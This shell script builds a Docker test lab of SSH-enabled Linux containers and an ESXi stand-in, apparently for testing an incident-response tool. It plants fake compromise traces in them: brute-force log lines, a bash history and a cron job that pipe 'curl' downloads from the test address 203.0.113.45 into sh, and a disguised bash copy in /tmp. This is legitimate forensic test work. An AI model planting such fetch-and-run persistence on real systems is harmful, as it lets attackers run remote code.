#!/bin/sh
# Real Linux distributions, and a stand-in for ESXi, as containers with an SSH server: for tests/live_servers.py.
#
#   sh tests/lab/servers.sh start <folder> [image ...]     writes <folder>/servers.txt (name, system, address), a key, and each server's own public key
#   sh tests/lab/servers.sh stop
#
# What is planted in them is harmless: made-up log lines, a history nobody typed, and a copy of `bash` that runs from /tmp and sleeps.
# AFA_DOCKER_ARGS and AFA_DOCKER_FIRST are for a build machine behind a proxy.
set -eu
here=$(cd "$(dirname "$0")" && pwd); label=afa-lab-server
stop() { ids=$(docker ps -aq --filter "label=$label"); [ -z "$ids" ] || docker rm -f $ids > /dev/null; }
[ "${1:-}" != stop ] || { stop; exit 0; }
[ "${1:-}" = start ] || { echo "start or stop"; exit 2; }
folder=$2; shift 2
[ $# -gt 0 ] || set -- debian:12 rockylinux:9 opensuse/leap:15.6 amazonlinux:2023 ubuntu:24.04
stop; mkdir -p "$folder"; rm -rf "$folder"/key "$folder"/key.pub "$folder"/servers.txt "$folder"/esxi-root "$folder"/esxi-root-made
ssh-keygen -q -t ed25519 -N '' -f "$folder/key"
key=$(cat "$folder/key.pub")

build() {        # image, script -> an image of its own
  tag="afa-lab-$(echo "$1" | tr -c 'a-z0-9.\n' -)"
  docker image inspect "$tag" > /dev/null 2>&1 && return 0
  docker rm -f afa-lab-build > /dev/null 2>&1 || true
  docker run --name afa-lab-build ${AFA_DOCKER_ARGS:-} "$1" sh -c "set -e; ${AFA_DOCKER_FIRST:-true}; $2" > /dev/null
  docker commit afa-lab-build "$tag" > /dev/null
  docker rm afa-lab-build > /dev/null
}
start() {        # name, system, what runs first
  docker run -d --label "$label" --name "afa-$1" --hostname "$1" "$tag" sh -c "$3
exec /usr/sbin/sshd -D -e" > /dev/null
  echo "$1 $2 $(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' "afa-$1")" >> "$folder/servers.txt"
}

last=
for image in "$@"; do
  build "$image" 'if command -v apt-get > /dev/null; then apt-get update -q; apt-get install -y -q openssh-server sudo; elif command -v dnf > /dev/null; then dnf install -y -q openssh-server sudo; else zypper -n -q install openssh sudo; fi; ssh-keygen -A; useradd -m -s /bin/bash ir; echo "ir ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/ir; chmod 440 /etc/sudoers.d/ir'
  name=$(echo "$image" | sed 's|.*/||; s|[:.].*||')
  # each one leads to the one before it, and the first one to nobody
  plant="mkdir -p /run/sshd /home/ir/.ssh /tmp/.cache-x; echo '$key' > /home/ir/.ssh/authorized_keys; chown -R ir /home/ir/.ssh; chmod 700 /home/ir/.ssh; rm -f /run/nologin
    log=/var/log/secure; day=\$(date -u '+%b %e')' '; zone=               # Red Hat's form: no year and no zone
    [ ! -f /etc/debian_version ] || { log=/var/log/auth.log; day=\$(date -u +%Y-%m-%d)T; zone=.000000+00:00; }
    i=10; while [ \$i -lt 25 ]; do echo \"\${day}00:00:\$i\$zone $name sshd[70]: Failed password for ir from 203.0.113.45 port 40022 ssh2\"; i=\$((i + 1)); done > \$log
    echo \"\${day}00:01:00\$zone $name sshd[71]: Accepted password for ir from 203.0.113.45 port 40023 ssh2\" >> \$log
    printf '%s\n' 'curl http://203.0.113.45/a.sh | sh' ${last:+"'ssh ir@$last'"} > /home/ir/.bash_history
    mkdir -p /etc/cron.d; echo '7 3 * * * root curl -s http://203.0.113.45/u | sh' > /etc/cron.d/upd
    cp \$(readlink -f /bin/bash) /tmp/.cache-x/upd; /tmp/.cache-x/upd -c 'while :; do sleep 1000; done' & "
  start "$name" linux "$plant"
  last=$(tail -n 1 "$folder/servers.txt" | cut -d' ' -f3)
done

# ESXi: Alpine has the same BusyBox shell. Its own commands are the stand-ins of esxi_host.py, at the places where a real host has them
PYTHONPATH="$here" python3 -c "
import esxi_host, sys
from pathlib import Path
esxi_host.build_root(Path(sys.argv[1]))" "$folder/esxi-root"
build alpine 'apk add -q openssh-server; ssh-keygen -A; rm -rf /var/spool/cron/crontabs /bin/ps; echo "PermitRootLogin yes" >> /etc/ssh/sshd_config; passwd -u root 2>/dev/null || true'
tar -C "$folder/esxi-root" -cf "$folder/esxi-root.tar" .
docker create --label "$label" --name afa-esx-07 --hostname esx-07 "$tag" sh -c "mkdir -p /root/.ssh; echo '$key' > /root/.ssh/authorized_keys; chmod 700 /root /root/.ssh; exec /usr/sbin/sshd -D -e" > /dev/null
docker cp - afa-esx-07:/ < "$folder/esxi-root.tar"
docker start afa-esx-07 > /dev/null
echo "esx-07 esxi $(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' afa-esx-07)" >> "$folder/servers.txt"
while read -r name _; do docker exec "afa-$name" cat /etc/ssh/ssh_host_ed25519_key.pub > "$folder/$name.pub"; done < "$folder/servers.txt"
sleep 2; cat "$folder/servers.txt"
